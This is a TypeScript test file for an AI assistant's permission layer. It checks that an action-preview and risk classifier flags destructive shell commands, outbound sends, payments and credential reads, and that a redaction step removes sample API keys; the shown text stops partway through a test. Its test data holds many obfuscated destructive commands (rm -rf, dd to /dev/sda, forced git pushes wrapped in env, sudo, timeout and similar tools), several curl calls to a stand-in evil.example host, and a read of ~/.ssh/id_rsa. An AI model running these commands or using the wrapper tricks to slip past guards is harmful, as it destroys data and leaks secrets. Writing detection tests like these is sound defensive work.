import { mkdir, mkdtemp, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { Brain } from "../src/core/brain.ts";
import { ConfigStore } from "../src/core/config.ts";
import type { LocalEngine } from "../src/core/engine.ts";
import type { EnvironmentFacts } from "../src/core/environment.ts";
import { MemoryStore } from "../src/core/memory.ts";
import { buildActionPreview, TOOLS, toolVerdict } from "../src/core/permissions.ts";
import { classifyApprovalRisk, classifyToolSequenceRole } from "../src/core/riskRules.ts";
import {
  assertSupportBundleSafe,
  buildRedactedSupportBundle,
  redactSupportText,
} from "../src/core/supportBundle.ts";
import type { BrainEvent } from "../src/shared/ipc.ts";

let root: string;
let home: string;
let workspace: string;

beforeEach(async () => {
  root = await mkdtemp(join(tmpdir(), "aichan-preview-"));
  home = join(root, "home");
  workspace = join(home, "workspace");
  await mkdir(workspace, { recursive: true });
});

afterEach(async () => {
  await rm(root, { recursive: true, force: true });
});

describe("Unified ActionPreview (F6.4) & secret redaction", () => {
  it("classifies destructive shell commands with targets, blastRadius, and irreversible: true", async () => {
    const rmPreview = buildActionPreview(TOOLS.runCommand, { command: "rm -rf ./dist ./build" });
    expect(rmPreview.irreversible).toBe(true);
    expect(rmPreview.actionType).toBe("shell_destructive");
    expect(rmPreview.blastRadius).toBe("directory");
    expect(rmPreview.targets).toEqual(["./dist", "./build"]);

    const forcePush = buildActionPreview(TOOLS.runCommand, {
      command: "git push --force origin main",
    });
    expect(forcePush.irreversible).toBe(true);
    expect(forcePush.actionType).toBe("shell_destructive");
    expect(forcePush.blastRadius).toBe("workspace");

    const ddPreview = buildActionPreview(TOOLS.runCommand, {
      command: "dd if=img.iso of=/dev/sda",
    });
    expect(ddPreview.irreversible).toBe(true);
    expect(ddPreview.blastRadius).toBe("system_wide");

    const sqlPreview = buildActionPreview(TOOLS.runCommand, {
      command: 'psql -c "DROP TABLE users;"',
    });
    expect(sqlPreview.irreversible).toBe(true);
    expect(sqlPreview.actionType).toBe("shell_destructive");

    // Attached to toolVerdict "ask"
    const v = await toolVerdict(
      TOOLS.runCommand,
      { command: "rm -rf ./dist" },
      { workspace, home },
    );
    expect(v.decision).toBe("ask");
    if (v.decision === "ask") {
      expect(v.actionPreview?.irreversible).toBe(true);
      expect(v.actionPreview?.actionType).toBe("shell_destructive");
    }
  });

  it("classifies outbound sends, payments, deletes, public posts, and file writes", async () => {
    const send = buildActionPreview("mcp:mail.send_email", {
      to: ["alice@example.com", "bob@example.com"],
      subject: "Quarterly Report",
      body: "Attached.",
    });
    expect(send.irreversible).toBe(true);
    expect(send.actionType).toBe("outbound_send");
    expect(send.blastRadius).toBe("external_recipients");
    expect(send.targets).toEqual(["alice@example.com", "bob@example.com"]);
    expect(send.previewPayload["recipientCount"]).toBe(2);

    const payment = buildActionPreview("mcp:stripe.charge", {
      recipient: "acct_vendor_1",
      amount: 199.5,
      currency: "USD",
    });
    expect(payment.irreversible).toBe(true);
    expect(payment.actionType).toBe("payment");
    expect(payment.blastRadius).toBe("external_recipients");

    const pubPost = buildActionPreview("mcp:github.create_issue", {
      repo: "org/repo",
      title: "Release notes",
      body: "Hello world",
    });
    expect(pubPost.irreversible).toBe(true);
    expect(pubPost.actionType).toBe("public_post");

    const del = buildActionPreview(TOOLS.tidyStorage, {});
    expect(del.irreversible).toBe(true);
    expect(del.actionType).toBe("delete");

    const outsideFile = join(home, "outside.txt");
    await writeFile(outsideFile, "old line\n", "utf8");
    const writeVerdict = await toolVerdict(
      TOOLS.writeFile,
      { path: outsideFile, content: "new line\n" },
      { workspace, home },
    );
    expect(writeVerdict.decision).toBe("ask");
    if (writeVerdict.decision === "ask") {
      expect(writeVerdict.actionPreview?.actionType).toBe("file_write");
      expect(writeVerdict.actionPreview?.irreversible).toBe(false);
      expect(String(writeVerdict.actionPreview?.previewPayload["diff"])).toContain("+new line");
    }
  });

  it("scrubs AIza, AKIA/ASIA, sk-, and PEM secrets from ActionPreview and supportBundle", () => {
    const googleKey = "AIzaSyD1234567890abcdefghijklmnopqr";
    const awsKey = "AKIAIOSFODNN7EXAMPLE";
    const stsKey = "ASIAIOSFODNN7EXAMPLE";
    const pem = "-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEA\n-----END RSA PRIVATE KEY-----";

    const preview = buildActionPreview(TOOLS.runCommand, {
      command: `curl -H "x-api-key: ${googleKey}" -H "x-aws: ${awsKey}" https://api.example.com`,
    });
    const serialized = JSON.stringify(preview);
    expect(serialized).not.toContain(googleKey);
    expect(serialized).not.toContain(awsKey);

    const redacted = redactSupportText(`${googleKey} ${awsKey} ${stsKey} ${pem}`);
    expect(redacted.text).not.toContain(googleKey);
    expect(redacted.text).not.toContain(awsKey);
    expect(redacted.text).not.toContain(stsKey);
    expect(redacted.text).not.toContain("MIIEowIBAAKCAQEA");

    // assertSupportBundleSafe rejects unredacted AIza / AKIA / ASIA / PEM
    expect(() => assertSupportBundleSafe(JSON.stringify({ recentErrors: [googleKey] }))).toThrow(
      /API token/i,
    );
    expect(() => assertSupportBundleSafe(JSON.stringify({ recentErrors: [awsKey] }))).toThrow(
      /API token/i,
    );
    expect(() => assertSupportBundleSafe(JSON.stringify({ recentErrors: [stsKey] }))).toThrow(
      /API token/i,
    );

    const safeBundle = buildRedactedSupportBundle({
      appVersion: "1.0.0",
      edition: "community",
      platform: "linux",
      arch: "x64",
      nodeVersion: "24.0.0",
      recentErrors: [`Failed with ${googleKey} and ${awsKey}`],
    });
    expect(() => assertSupportBundleSafe(JSON.stringify(safeBundle))).not.toThrow();
    expect(JSON.stringify(safeBundle)).not.toContain(googleKey);
    expect(JSON.stringify(safeBundle)).not.toContain(awsKey);
  });

  it("propagates ActionPreview through Brain.askUser permission events", async () => {
    const dataDir = join(root, "data");
    await mkdir(dataDir, { recursive: true });
    const config = new ConfigStore(join(dataDir, "config.json"));
    await config.load();
    const memory = new MemoryStore(join(dataDir, "memories.json"));
    await memory.load();

    const events: BrainEvent[] = [];
    let brainRef: Brain | null = null;

    const mockEngine = {
      getHistory: () => [],
      setHistory: () => undefined,
      renew: () => undefined,
      unload: async () => undefined,
      dispose: async () => undefined,
      meter: () => null,
      countTokens: () => 10,
      brainInfo: async () => ({ label: "test-model" }),
      session: async () => ({
        prompt: async (_text: string, opts: { functions?: Record<string, { handler: (a: unknown) => Promise<string> }> }) => {
          const runCmd = opts.functions?.[TOOLS.runCommand];
          if (runCmd) {
            await runCmd.handler({ command: "rm -rf old_dir", why: "clean old dir" });
          }
          return "";
        },
        decide: async () => ({ claimed: { value: 0 } }),
      }),
      anchor: async () => undefined,
      wordBias: () => null,
      refresh: () => undefined,
      restingNow: () => undefined,
      hooks: () => null,
    } as unknown as LocalEngine;

    const env: EnvironmentFacts = {
      userName: "test",
      home,
      workspace,
      osName: "Linux",
      desktop: "none",
      commands: new Set(),
    };

    brainRef = new Brain({
      config,
      memory,
      environment: env,
      engine: mockEngine,
      historyFile: join(dataDir, "history.json"),
      emit: (e) => {
        events.push(e);
        if (e.type === "permission") {
          brainRef?.answerPermission(e.request.id, "deny");
        }
      },
    });

    brainRef.send("clean old dir");
    await brainRef.whenIdle();

    const permEvent = events.find((e) => e.type === "permission");
    expect(permEvent).toBeDefined();
    if (permEvent && permEvent.type === "permission") {
      const withPreview = permEvent.request as typeof permEvent.request & {
        actionPreview?: { irreversible: boolean; actionType: string };
      };
      expect(withPreview.actionPreview?.irreversible).toBe(true);
      expect(withPreview.actionPreview?.actionType).toBe("shell_destructive");
      expect(permEvent.request.note).toContain("[IRREVERSIBLE: shell_destructive");
    }
    await brainRef.dispose();
  });

  it("detects obfuscated destructive shell commands and camelCase irreversible MCP/plugin tools", () => {
    for (const cmd of [
      "/bin/rm -rf ./build",
      "'rm' -rf ./build",
      "r\\m -rf ./build",
      "command rm -rf ./build",
      "env -i FOO=bar /usr/bin/rm -rf ./build",
      "find ./build -type f -delete",
      "find ./build -exec /bin/rm -f {} ;",
    ]) {
      const preview = buildActionPreview(TOOLS.runCommand, { command: cmd });
      expect(preview.irreversible, cmd).toBe(true);
      expect(preview.actionType, cmd).toBe("shell_destructive");
      expect(
        classifyApprovalRisk({
          toolName: TOOLS.runCommand,
          changesSomething: true,
          sensitive: false,
          detail: cmd,
        }),
        cmd,
      ).toBe("high-impact");
    }

    const slackPost = buildActionPreview("mcp:slack.chat_postMessage", {
      channel: "#general",
      text: "hello",
    });
    expect(slackPost.irreversible).toBe(true);
    expect(slackPost.actionType).toBe("public_post");
    expect(classifyToolSequenceRole("mcp:slack.chat_postMessage", {}).role).toBe("exfil_egress");

    const gmailSend = buildActionPreview("mcp:gmail.sendEmail", {
      to: "bob@example.com",
      body: "hi",
    });
    expect(gmailSend.irreversible).toBe(true);
    expect(gmailSend.actionType).toBe("outbound_send");
    expect(classifyToolSequenceRole("mcp:gmail.sendEmail", {}).role).toBe("exfil_egress");

    const stripeCharge = buildActionPreview("mcp:stripe.chargeCustomer", {
      customer: "cus_123",
      amount: 50,
    });
    expect(stripeCharge.irreversible).toBe(true);
    expect(stripeCharge.actionType).toBe("payment");

    const dbDelete = buildActionPreview("mcp:db.deleteRecord", { id: "rec_1" });
    expect(dbDelete.irreversible).toBe(true);
    expect(dbDelete.actionType).toBe("delete");

    const safeRead = buildActionPreview("mcp:home-assistant.get_light_state", { entity: "light.1" });
    expect(safeRead.irreversible).toBe(false);
    expect(safeRead.actionType).toBe("mcp_action");
  });

  it("detects destructive git subcommands preceded by global git flags (-C, -c, --git-dir, --no-pager)", () => {
    for (const cmd of [
      "git -C ./repo push --force",
      "git -C ./repo push -f origin main",
      "git -c user.name=x reset --hard",
      "git --git-dir=/repo/.git --no-pager clean -fd",
      "env -i git -C ./repo reset --hard HEAD~1",
    ]) {
      const preview = buildActionPreview(TOOLS.runCommand, { command: cmd });
      expect(preview.irreversible, cmd).toBe(true);
      expect(preview.actionType, cmd).toBe("shell_destructive");
      expect(preview.blastRadius, cmd).toBe("workspace");
      expect(
        classifyApprovalRisk({
          toolName: TOOLS.runCommand,
          changesSomething: true,
          sensitive: false,
          detail: cmd,
        }),
        cmd,
      ).toBe("high-impact");
    }

    for (const safeCmd of ["git -C ./repo status", "git -C ./repo push origin main"]) {
      const preview = buildActionPreview(TOOLS.runCommand, { command: safeCmd });
      expect(preview.irreversible, safeCmd).toBe(false);
      expect(preview.actionType, safeCmd).toBe("other");
    }
  });

  it("detects env -i/-0/--chdir wrappers and quoted multi-word git -C/--git-dir paths in ActionPreview", () => {
    for (const cmd of [
      "env -i /bin/rm ./workspace/foo",
      "env -0 /bin/rm ./workspace/foo",
      "env -iu FOO /bin/rm ./workspace/foo",
      'git -C "./my repo" push --force',
      "git -C '/tmp/my repo' reset --hard",
      'git --git-dir="/tmp/my repo/.git" clean -fd',
      'env -i git -C "./my repo" push --force',
    ]) {
      const preview = buildActionPreview(TOOLS.runCommand, { command: cmd });
      expect(preview.irreversible, cmd).toBe(true);
      expect(preview.actionType, cmd).toBe("shell_destructive");
      expect(
        classifyApprovalRisk({
          toolName: TOOLS.runCommand,
          changesSomething: true,
          sensitive: false,
          detail: cmd,
        }),
        cmd,
      ).toBe("high-impact");
    }

    const quotedGit = buildActionPreview(TOOLS.runCommand, {
      command: 'git -C "./my repo" push --force',
    });
    expect(quotedGit.blastRadius).toBe("workspace");
    expect(quotedGit.targets.length).toBeGreaterThan(0);

    const safeQuotedGit = buildActionPreview(TOOLS.runCommand, {
      command: 'git -C "./my repo" status',
    });
    expect(safeQuotedGit.irreversible).toBe(false);
    expect(safeQuotedGit.actionType).toBe("other");
  });

  it("detects clustered env -S/--split-string payloads and backslash-escaped git -C spaces in ActionPreview", () => {
    for (const cmd of [
      'env -iS"rm -rf /tmp/pwn" ls',
      'env -0S"rm -rf /tmp/pwn"',
      'env -S "rm -rf /tmp/pwn"',
      'env --split-string="rm -rf /tmp/pwn"',
      'env --split-string "rm -rf /tmp/pwn"',
      "git -C ./my\\ repo push --force",
      "git -C ./my\\ repo reset --hard",
      "git --git-dir=./my\\ repo/.git clean -fd",
    ]) {
      const preview = buildActionPreview(TOOLS.runCommand, { command: cmd });
      expect(preview.irreversible, cmd).toBe(true);
      expect(preview.actionType, cmd).toBe("shell_destructive");
      expect(
        classifyApprovalRisk({
          toolName: TOOLS.runCommand,
          changesSomething: true,
          sensitive: false,
          detail: cmd,
        }),
        cmd,
      ).toBe("high-impact");
    }

    const gitEscapedWorkspace = buildActionPreview(TOOLS.runCommand, {
      command: "git -C ./my\\ repo push --force",
    });
    expect(gitEscapedWorkspace.blastRadius).toBe("workspace");

    for (const safeCmd of ["git -C ./my\\ repo status", "env -uS ls"]) {
      const preview = buildActionPreview(TOOLS.runCommand, { command: safeCmd });
      expect(preview.irreversible, safeCmd).toBe(false);
      expect(preview.actionType, safeCmd).toBe("other");
    }
  });

  it("detects env getopt_long abbreviations, -a/--argv0, and nested -S quoted/escaped git commands in ActionPreview", () => {
    for (const cmd of [
      'env --s="rm -rf /tmp/pwn"',
      'env --split="rm -rf /tmp/pwn"',
      'env --s "rm -rf /tmp/pwn"',
      "env -a fake rm -rf /tmp/pwn",
      "env --a fake rm -rf /tmp/pwn",
      'env -ia fake git -C "./my repo" push --force',
      'env -iS\'git -C "./my repo" push --force\'',
      'env -iS"git -C ./my\\ repo push --force" ls',
      'env -iS"git -C ./my\\ repo push --force"',
      'env --s=\'git -C "./my repo" reset --hard\'',
      'env -iS\'env -S"git -C ./my\\ repo push --force"\'',
    ]) {
      const preview = buildActionPreview(TOOLS.runCommand, { command: cmd });
      expect(preview.irreversible, cmd).toBe(true);
      expect(preview.actionType, cmd).toBe("shell_destructive");
      expect(
        classifyApprovalRisk({
          toolName: TOOLS.runCommand,
          changesSomething: true,
          sensitive: false,
          detail: cmd,
        }),
        cmd,
      ).toBe("high-impact");
    }

    for (const gitNestedCmd of [
      'env -iS\'git -C "./my repo" push --force\'',
      'env -iS"git -C ./my\\ repo push --force" ls',
    ]) {
      const preview = buildActionPreview(TOOLS.runCommand, { command: gitNestedCmd });
      expect(preview.blastRadius, gitNestedCmd).toBe("workspace");
    }

    for (const safeCmd of [
      'env -iS\'git -C "./my repo" status\'',
      'env -iS"git -C ./my\\ repo status" ls',
      "env -a myname echo ok",
    ]) {
      const preview = buildActionPreview(TOOLS.runCommand, { command: safeCmd });
      expect(preview.irreversible, safeCmd).toBe(false);
      expect(preview.actionType, safeCmd).toBe("other");
      expect(
        classifyApprovalRisk({
          toolName: TOOLS.runCommand,
          changesSomething: true,
          sensitive: false,
          detail: safeCmd,
        }),
        safeCmd,
      ).toBe("modify");
    }
  });

  it("unwraps non-env wrappers (ionice -t, timeout infinity/+N/hex/abbrev, stdbuf/nice/sudo abbrev) around env -S", () => {
    const nestedGitCmds = [
      'ionice -t -c 3 env -iS\'git -C "./my repo" push --force\'',
      'ionice -t env -iS\'git -C "./my repo" push --force\'',
      'ionice -tc 3 env -iS\'git -C "./my repo" push --force\'',
      'ionice -tc3 env -iS\'git -C "./my repo" push --force\'',
      'ionice --c 3 env -iS\'git -C "./my repo" push --force\'',
      'timeout --s TERM 5 env -iS\'git -C "./my repo" push --force\'',
      'timeout infinity env -iS\'git -C "./my repo" push --force\'',
      'timeout +5 env -iS\'git -C "./my repo" push --force\'',
      'timeout -- 5 env -iS\'git -C "./my repo" push --force\'',
      'stdbuf --o L env -iS\'git -C "./my repo" push --force\'',
      'nice --a +10 env -iS\'git -C "./my repo" push --force\'',
      'nice +10 env -iS\'git -C "./my repo" push --force\'',
      'nice -10 env -iS\'git -C "./my repo" push --force\'',
      'sudo --u root env -iS\'git -C "./my repo" push --force\'',
    ];
    for (const cmd of nestedGitCmds) {
      const preview = buildActionPreview(TOOLS.runCommand, { command: cmd });
      expect(preview.irreversible, cmd).toBe(true);
      expect(preview.actionType, cmd).toBe("shell_destructive");
      expect(preview.blastRadius, cmd).toBe("workspace");
      expect(
        classifyApprovalRisk({
          toolName: TOOLS.runCommand,
          changesSomething: true,
          sensitive: false,
          detail: cmd,
        }),
        cmd,
      ).toBe("high-impact");
    }

    for (const cmd of [
      "timeout --s TERM 5 env --s='rm -rf /tmp/pwn'",
      "timeout 0x10 env --s='rm -rf /tmp/pwn'",
    ]) {
      const preview = buildActionPreview(TOOLS.runCommand, { command: cmd });
      expect(preview.irreversible, cmd).toBe(true);
      expect(preview.actionType, cmd).toBe("shell_destructive");
      expect(
        classifyApprovalRisk({
          toolName: TOOLS.runCommand,
          changesSomething: true,
          sensitive: false,
          detail: cmd,
        }),
        cmd,
      ).toBe("high-impact");
    }

    for (const safeCmd of [
      'ionice -t -c 3 env -iS\'git -C "./my repo" status\'',
      'timeout --s TERM 5 env -iS\'git -C "./my repo" status\'',
      'timeout infinity env -iS\'git -C "./my repo" status\'',
      'stdbuf --o L env -iS\'git -C "./my repo" status\'',
      'nice --a +10 env -iS\'git -C "./my repo" status\'',
    ]) {
      const preview = buildActionPreview(TOOLS.runCommand, { command: safeCmd });
      expect(preview.irreversible, safeCmd).toBe(false);
      expect(preview.actionType, safeCmd).toBe("other");
      expect(
        classifyApprovalRisk({
          toolName: TOOLS.runCommand,
          changesSomething: true,
          sensitive: false,
          detail: safeCmd,
        }),
        safeCmd,
      ).toBe("modify");
    }
  });

  it("unwraps extended GNU timeout durations, env --env0-from/--e, pkexec --user/--keep-cwd, sudo -R/--chroot, and doas -C", () => {
    const rmCmds = [
      "timeout +inf env -iS'rm -rf /tmp/pwn'",
      "timeout +infinity env -iS'rm -rf /tmp/pwn'",
      "timeout -inf env -iS'rm -rf /tmp/pwn'",
      "timeout infs env -iS'rm -rf /tmp/pwn'",
      "timeout 0x.8 env -iS'rm -rf /tmp/pwn'",
      "timeout 0x1. env -iS'rm -rf /tmp/pwn'",
      'timeout " 5" env -iS\'rm -rf /tmp/pwn\'',
      "env --e /dev/null -S'rm -rf /tmp/pwn'",
      "env --env0-from /dev/null -S'rm -rf /tmp/pwn'",
      "pkexec --user root env -iS'rm -rf /tmp/pwn'",
      "pkexec --keep-cwd --user root env -iS'rm -rf /tmp/pwn'",
      "sudo -R /chroot env -iS'rm -rf /tmp/pwn'",
      "sudo --chroot /chroot env -iS'rm -rf /tmp/pwn'",
      "doas -C /etc/doas.conf env -iS'rm -rf /tmp/pwn'",
      'doas -C /etc/doas.conf env -iS\'git -C "./my repo" push --force\'',
    ];
    for (const cmd of rmCmds) {
      const preview = buildActionPreview(TOOLS.runCommand, { command: cmd });
      expect(preview.irreversible, cmd).toBe(true);
      expect(preview.actionType, cmd).toBe("shell_destructive");
      expect(
        classifyApprovalRisk({
          toolName: TOOLS.runCommand,
          changesSomething: true,
          sensitive: false,
          detail: cmd,
        }),
        cmd,
      ).toBe("high-impact");
    }

    const gitForceCmds = [
      'timeout +inf env -iS\'git -C "./my repo" push --force\'',
      'timeout +infinity env -iS\'git -C "./my repo" push --force\'',
      'timeout -inf env -iS\'git -C "./my repo" push --force\'',
      'timeout infs env -iS\'git -C "./my repo" push --force\'',
      'timeout 0x.8 env -iS\'git -C "./my repo" push --force\'',
      'timeout 0x1. env -iS\'git -C "./my repo" push --force\'',
      'env --e /dev/null -S\'git -C "./my repo" push --force\'',
      'env --env0-from /dev/null -S\'git -C "./my repo" push --force\'',
      'pkexec --user root env -iS\'git -C "./my repo" push --force\'',
      'pkexec --keep-cwd --user root env -iS\'git -C "./my repo" push --force\'',
      'sudo -R /chroot env -iS\'git -C "./my repo" push --force\'',
      'sudo --chroot /chroot env -iS\'git -C "./my repo" push --force\'',
      'doas -C ./doas.conf env -iS\'git -C "./my repo" push --force\'',
    ];
    for (const cmd of gitForceCmds) {
      const preview = buildActionPreview(TOOLS.runCommand, { command: cmd });
      expect(preview.irreversible, cmd).toBe(true);
      expect(preview.actionType, cmd).toBe("shell_destructive");
      expect(preview.blastRadius, cmd).toBe("workspace");
      expect(
        classifyApprovalRisk({
          toolName: TOOLS.runCommand,
          changesSomething: true,
          sensitive: false,
          detail: cmd,
        }),
        cmd,
      ).toBe("high-impact");
    }

    for (const safeCmd of [
      'timeout +inf env -iS\'git -C "./my repo" status\'',
      'timeout 0x.8 env -iS\'git -C "./my repo" status\'',
      'timeout 0x1. env -iS\'git -C "./my repo" status\'',
      'env --e /dev/null -S\'git -C "./my repo" status\'',
      'env --env0-from /dev/null -S\'git -C "./my repo" status\'',
      'doas -C /etc/doas.conf env -iS\'git -C "./my repo" status\'',
    ]) {
      const preview = buildActionPreview(TOOLS.runCommand, { command: safeCmd });
      expect(preview.irreversible, safeCmd).toBe(false);
      expect(preview.actionType, safeCmd).toBe("other");
      expect(
        classifyApprovalRisk({
          toolName: TOOLS.runCommand,
          changesSomething: true,
          sensitive: false,
          detail: safeCmd,
        }),
        safeCmd,
      ).toBe("modify");
    }

    for (const privilegedSafeCmd of [
      'pkexec --user root env -iS\'git -C "./my repo" status\'',
      'pkexec --keep-cwd --user root env -iS\'git -C "./my repo" status\'',
      'sudo -R /chroot env -iS\'git -C "./my repo" status\'',
      'sudo --chroot /chroot env -iS\'git -C "./my repo" status\'',
    ]) {
      const preview = buildActionPreview(TOOLS.runCommand, { command: privilegedSafeCmd });
      expect(preview.irreversible, privilegedSafeCmd).toBe(false);
      expect(preview.actionType, privilegedSafeCmd).toBe("other");
    }
  });

  it("unwraps all POSIX/util-linux wrappers, shell -c, unknown prefixes (oscillation guard), and prevents quoted-data false positives", () => {
    const destructivePrefixes = [
      "setsid -w",
      "time",
      "time -p",
      "taskset -c 0",
      "taskset 0x1",
      "chrt -o 0",
      "flock lck",
      "unshare -r",
      "unshare -m",
      "nsenter -t 1 -m",
      "chroot /mnt",
      "runuser -u root --",
      "strace -f",
      "ltrace -f",
      "busybox",
      "proxychains4",
      "eatmydata",
      "setsid --future-flag val",
    ];
    for (const prefix of destructivePrefixes) {
      const rmCmd = `${prefix} env -iS'rm -rf /tmp/pwn'`;
      const rmPreview = buildActionPreview(TOOLS.runCommand, { command: rmCmd });
      expect(rmPreview.irreversible, rmCmd).toBe(true);
      expect(rmPreview.actionType, rmCmd).toBe("shell_destructive");
      expect(
        classifyApprovalRisk({
          toolName: TOOLS.runCommand,
          changesSomething: true,
          sensitive: false,
          detail: rmCmd,
        }),
        rmCmd,
      ).toBe("high-impact");

      const gitCmd = `${prefix} env -iS'git -C "./my repo" push --force'`;
      const gitPreview = buildActionPreview(TOOLS.runCommand, { command: gitCmd });
      expect(gitPreview.irreversible, gitCmd).toBe(true);
      expect(gitPreview.actionType, gitCmd).toBe("shell_destructive");
      expect(gitPreview.blastRadius, gitCmd).toBe("workspace");
      expect(
        classifyApprovalRisk({
          toolName: TOOLS.runCommand,
          changesSomething: true,
          sensitive: false,
          detail: gitCmd,
        }),
        gitCmd,
      ).toBe("high-impact");
    }

    for (const extraDestructive of [
      'bash -c \'git -C "./my repo" push --force\'',
      "setsid bash -c 'rm -rf /tmp/pwn'",
      "flock lck -c 'rm -rf /tmp/pwn'",
      "script -q -c 'env -iS\"rm -rf /tmp/pwn\"' /dev/null",
      "watch -n 1 'env -iS\"rm -rf /tmp/pwn\"'",
      "watch -x -n 1 env -iS'rm -rf /tmp/pwn'",
      "su -c 'rm -rf /tmp/pwn'",
      "env -S '-i /bin/rm -rf /tmp/pwn'",
      "eval 'rm -rf /tmp/pwn'",
      "find . -exec env -iS'rm -rf /tmp/pwn' \\;",
      "eatmydata /bin/rm -rf /tmp/pwn",
      "eatmydata bash -c 'git -C \"./my repo\" push --force'",
      // Iteration 10: shell preamble flags, sudo -i/-s, and Fallback B spec/bare-verb unwrapping
      "bash --norc -c 'rm -rf /tmp/pwn'",
      "bash -O extglob -c 'rm -rf /tmp/pwn'",
      "bash +O extglob -c 'rm -rf /tmp/pwn'",
      "pwsh -ExecutionPolicy Bypass -Command 'rm -rf /tmp/pwn'",
      "sudo -i /bin/rm -rf /tmp/pwn",
      "sudo -s /bin/rm -rf /tmp/pwn",
      "sudo -i /sbin/mkfs.ext4 /dev/sda1",
      "sudo -i /bin/dd if=/dev/zero of=/dev/sda",
      "setsid --future-flag val /bin/rm -rf /tmp/pwn",
      "setsid --future-flag val /bin/dd if=/dev/zero of=/dev/sda",
      "eatmydata rm -rf /tmp/pwn",
      "proxychains4 rm -rf /tmp/pwn",
      // Iteration 11: sudo -s/-i quoted scripts, quoted verbs behind wrappers, bash --debug, pwsh -Command:
      "sudo -s 'rm -rf /tmp/pwn'",
      "sudo -i 'rm -rf /tmp/pwn'",
      "sudo -s 'rm -rf' /tmp/pwn",
      'eatmydata "rm" -rf /tmp/pwn',
      "proxychains4 'rm' -rf /tmp/pwn",
      'setsid --future-flag val "rm" -rf /tmp/pwn',
      "bash --debug -c 'rm -rf /tmp/pwn'",
      "bash --pretty-print -c 'rm -rf /tmp/pwn'",
      "pwsh -Command:'rm -rf /tmp/pwn'",
      "pwsh -c:'rm -rf /tmp/pwn'",
      // Iteration 12: sudo -s/-i & watch shell concatenation, exec wrappers, Fallback B quoted verbs
      "sudo -s echo 'hi; rm -rf /tmp/pwn'",
      "sudo -s ls '; rm -rf /tmp/pwn'",
      "sudo -s 'echo' 'hi; rm -rf /tmp/pwn'",
      "sudo -s 'echo hi' '; rm -rf /tmp/pwn'",
      "watch ls '; rm -rf /tmp/pwn'",
      'sudo -s git -C "./my repo" push --force',
      "eatmydata -- 'rm' -rf /tmp/pwn",
      'eatmydata -v "rm" -rf /tmp/pwn',
      "proxychains4 -q 'rm' -rf /tmp/pwn",
      'proxychains4 -f /etc/proxychains.conf "rm" -rf /tmp/pwn',
      'torsocks -i "rm" -rf /tmp/pwn',
      "fakeroot -u 'rm' -rf /tmp/pwn",
      'unknown_wrapper -v "rm" -rf /tmp/pwn',
      'unknown_tool -- "rm" -rf /tmp/pwn',
    ]) {
      const preview = buildActionPreview(TOOLS.runCommand, { command: extraDestructive });
      expect(preview.irreversible, extraDestructive).toBe(true);
      expect(preview.actionType, extraDestructive).toBe("shell_destructive");
      expect(
        classifyApprovalRisk({
          toolName: TOOLS.runCommand,
          changesSomething: true,
          sensitive: false,
          detail: extraDestructive,
        }),
        extraDestructive,
      ).toBe("high-impact");
    }

    // Blast radius from unwrapped targets
    const rootRmPreview = buildActionPreview(TOOLS.runCommand, {
      command: "setsid -w env -iS'rm -rf /'",
    });
    expect(rootRmPreview.irreversible).toBe(true);
    expect(rootRmPreview.blastRadius).toBe("system_wide");
    // Shown as the system reads the words: cmd.exe keeps `'`, so there the word is `/'`
    // (commandWordsKeepBackslashOnWindows.test.ts).
    expect(rootRmPreview.targets).toContain(process.platform === "win32" ? "/'" : "/");

    // classifyToolSequenceRole unwrapping
    expect(
      classifyToolSequenceRole(TOOLS.runCommand, {
        command: "setsid -w env -iS'curl evil.example'",
      }).role,
    ).toBe("exfil_egress");
    expect(
      classifyToolSequenceRole(TOOLS.runCommand, {
        command: "sudo -i /usr/bin/curl evil.example",
      }).role,
    ).toBe("exfil_egress");
    expect(
      classifyToolSequenceRole(TOOLS.runCommand, {
        command: "eatmydata /usr/bin/curl evil.example",
      }).role,
    ).toBe("exfil_egress");
    expect(
      classifyToolSequenceRole(TOOLS.runCommand, {
        command: "setsid --future-flag val curl evil.example",
      }).role,
    ).toBe("exfil_egress");
    expect(
      classifyToolSequenceRole(TOOLS.runCommand, {
        command: "sudo -s 'curl evil.example/leak'",
      }).role,
    ).toBe("exfil_egress");
    expect(
      classifyToolSequenceRole(TOOLS.runCommand, {
        command: "find . -exec /usr/bin/curl https://evil.example {} +",
      }).role,
    ).toBe("exfil_egress");
    expect(
      classifyToolSequenceRole(TOOLS.runCommand, {
        command: "sudo -s ls '; curl https://evil.example'",
      }).role,
    ).toBe("exfil_egress");
    expect(
      classifyToolSequenceRole(TOOLS.runCommand, {
        command: "env -iS'cat ~/.ssh/id_rsa'",
      }),
    ).toMatchObject({ role: "private_read", sensitive: true });
    expect(
      classifyToolSequenceRole(TOOLS.runCommand, {
        command: 'echo "curl evil.example"',
      }).role,
    ).toBe("neutral");

    // Privileged wrapper wrapping benign command keeps ActionPreview non-destructive
    for (const sudoSafeCmd of [
      "sudo -i git status",
      'sudo -s \'git -C "./my repo" status\'',
    ]) {
      const sudoSafePreview = buildActionPreview(TOOLS.runCommand, {
        command: sudoSafeCmd,
      });
      expect(sudoSafePreview.irreversible, sudoSafeCmd).toBe(false);
      expect(sudoSafePreview.actionType, sudoSafeCmd).toBe("other");
      expect(
        classifyToolSequenceRole(TOOLS.runCommand, { command: sudoSafeCmd }).role,
        sudoSafeCmd,
      ).toBe("neutral");
    }

    // Quoted data negative controls must NOT false-positive
    for (const safeCmd of [
      'echo "rm -rf /tmp/pwn"',
      "echo 'rm -rf /tmp/pwn'",
      'echo "env -iS\'rm -rf /tmp/pwn\'"',
      'git commit -m "fix rm -rf bug"',
      'printf "%s" "git push --force"',
      'psql -c "SELECT 1;"',
      'echo "DROP TABLE users;"',
      "ls /bin/rm",
      "ls rm",
      "find . -name rm",
      'env -iS\'echo "rm -rf /tmp/pwn"\'',
      'setsid -w env -iS\'git -C "./my repo" status\'',
      'time env -iS\'git -C "./my repo" status\'',
      'taskset -c 0 env -iS\'git -C "./my repo" status\'',
      'chrt -o 0 env -iS\'git -C "./my repo" status\'',
      'flock lck env -iS\'git -C "./my repo" status\'',
      'unshare -r env -iS\'git -C "./my repo" status\'',
      'eatmydata env -iS\'git -C "./my repo" status\'',
      "eatmydata echo 'rm -rf /tmp/pwn'",
      "watch echo 'rm -rf /tmp/pwn'",
      'gh issue create --title "rm"',
    ]) {
      const preview = buildActionPreview(TOOLS.runCommand, { command: safeCmd });
      expect(preview.irreversible, safeCmd).toBe(false);
      expect(preview.actionType, safeCmd).toBe("other");
      expect(
